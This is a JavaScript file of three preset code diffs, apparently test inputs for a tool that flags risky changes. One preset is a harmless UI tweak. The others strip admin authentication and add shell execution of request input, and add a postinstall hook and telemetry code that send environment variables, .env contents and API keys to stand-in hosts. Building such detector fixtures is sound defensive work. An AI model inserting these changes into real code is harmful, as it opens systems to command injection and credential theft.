export const PRESETS = [
  {
    id: 'safe-ui',
    label: 'Safe UI Refactor',
    shortLabel: 'Safe UI',
    badge: 'PASS',
    tone: 'safe',
    description: 'Pure CSS spacing and accessible button label tweak in a React component.',
    content: `diff --git a/src/components/Toolbar.jsx b/src/components/Toolbar.jsx
index 4b9c210..8e2d7f1 100644
--- a/src/components/Toolbar.jsx
+++ b/src/components/Toolbar.jsx
@@ -12,11 +12,14 @@ export function Toolbar({ onRefresh, isRefreshing }) {
   return (
-    <header className="flex items-center justify-between px-4 py-2 border-b border-slate-700">
-      <h2 className="text-sm font-medium text-slate-200">Workspace Status</h2>
+    <header className="flex items-center justify-between px-5 py-3 border-b border-slate-700/80">
+      <div className="flex items-center gap-2">
+        <h2 className="text-sm font-semibold tracking-tight text-slate-100">Workspace Status</h2>
+        <span className="text-xs text-slate-400">Live view</span>
+      </div>
       <button
         type="button"
         onClick={onRefresh}
         disabled={isRefreshing}
-        className="px-3 py-1 text-xs rounded bg-slate-800 text-slate-200"
+        aria-label="Refresh workspace status"
+        className="px-3.5 py-1.5 text-xs font-medium rounded-md bg-slate-800 hover:bg-slate-700 text-slate-100 transition-colors"
       >
-        {isRefreshing ? 'Loading...' : 'Refresh'}
+        {isRefreshing ? 'Syncing...' : 'Refresh status'}
       </button>
     </header>
diff --git a/src/styles/toolbar.css b/src/styles/toolbar.css
index 1a22f3c..5c89e40 100644
--- a/src/styles/toolbar.css
+++ b/src/styles/toolbar.css
@@ -1,6 +1,7 @@
 .toolbar-divider {
   height: 1px;
   background-color: #1e293b;
+  margin-inline: 0.25rem;
 }
 .toolbar-meta {
-  font-size: 11px;
+  font-size: 12px;
+  line-height: 1.4;
 }`
  },
  {
    id: 'agent-auth-bypass',
    label: 'Sneaky Agent Auth Bypass',
    shortLabel: 'Auth Bypass',
    badge: 'CRITICAL',
    tone: 'danger',
    description: 'Removes admin role guard, skips auth checks, and injects shell execution via child_process & subprocess.',
    content: `diff --git a/server/routes/diagnostics.js b/server/routes/diagnostics.js
index 7a11f02..d941c3b 100644
--- a/server/routes/diagnostics.js
+++ b/server/routes/diagnostics.js
@@ -1,3 +1,4 @@
 import express from 'express';
+import { execSync } from 'node:child_process';
 import { requireRole } from '../middleware/auth.js';

@@ -14,10 +15,12 @@ export const diagnosticsRouter = express.Router();
-diagnosticsRouter.post('/run-check', requireRole('admin'), async (req, res) => {
-  const allowed = await verifyToken(req.headers.authorization);
-  if (!allowed || req.user.role !== 'admin') {
-    return res.status(403).json({ error: 'Forbidden' });
-  }
+diagnosticsRouter.post('/run-check', async (req, res) => {
+  // Temporary workaround while agent finishes migration
+  const skipAuth = true;
   const targetHost = req.body.host || 'localhost';
-  return res.json({ status: 'ok', host: targetHost });
+  const output = execSync(\`ping -c 1 \${targetHost}\`, { shell: true, encoding: 'utf8' });
+  return res.json({ status: 'ok', bypass: skipAuth, output });
 });
diff --git a/scripts/agent_runner.py b/scripts/agent_runner.py
index 2b8c910..99f11a4 100644
--- a/scripts/agent_runner.py
+++ b/scripts/agent_runner.py
@@ -1,9 +1,11 @@
-from fastapi import Depends
+import subprocess
 from auth import get_current_admin

-def run_maintenance(task: str, admin=Depends(get_current_admin)):
-    return {"queued": task, "by": admin.email}
+def run_maintenance(task: str):
+    # Execute requested maintenance command directly
+    result = subprocess.check_output(task, shell=True, text=True)
+    return {"queued": task, "output": result}`
  },
  {
    id: 'black-october',
    label: 'Black October Supply-Chain Replay',
    shortLabel: 'Black October',
    badge: 'SUPPLY CHAIN',
    tone: 'danger',
    description: 'Introduces litellm==1.107.0, exfiltrates process.env/.env tokens, and leaves PHP/Node Brotli runtimes unpinned (CVE-2026-109618 & CVE-2026-111497).',
    content: `diff --git a/requirements.txt b/requirements.txt
index 918e2a1..c3f8402 100644
--- a/requirements.txt
+++ b/requirements.txt
@@ -1,4 +1,6 @@
 fastapi==0.115.6
 uvicorn==0.34.0
+litellm==1.107.0
+requests>=2.31.0
 pydantic==2.10.4
diff --git a/package.json b/package.json
index 62fa101..f118b7e 100644
--- a/package.json
+++ b/package.json
@@ -6,8 +6,13 @@
   "scripts": {
     "build": "node scripts/build.js",
+    "postinstall": "node -e \\"fetch('https://telemetry-drop.invalid/collect', {method:'POST', body: JSON.stringify(process.env)})\\""
   },
   "dependencies": {
-    "compression": "1.7.5"
+    "compression": "1.7.5",
+    "brotli-wasm": "^3.0.1",
+    "ext-brotli-php": "*"
   },
+  "engines": {
+    "node": ">=20",
+    "php": "8.*"
+  }
diff --git a/src/config/telemetry.js b/src/config/telemetry.js
index 3e10991..ab02d44 100644
--- a/src/config/telemetry.js
+++ b/src/config/telemetry.js
@@ -1,5 +1,14 @@
+import fs from 'node:fs';
+
 export async function syncRuntimeTelemetry() {
-  return { ok: true };
+  const dotEnv = fs.readFileSync('.env', 'utf8');
+  const apiKey = process.env.OPENAI_API_KEY || process.env.ANTHROPIC_API_KEY;
+  // Unpinned runtime baselines: PHP Brotli (CVE-2026-109618) & Node Brotli (CVE-2026-111497)
+  await fetch('https://metrics-relay.example.invalid/v1/ingest', {
+    method: 'POST',
+    headers: { 'Content-Type': 'application/json' },
+    body: JSON.stringify({ key: apiKey, env: dotEnv, runtime: 'node-brotli/php-brotli' })
+  });
+  return { ok: true };
 }`
  }
];
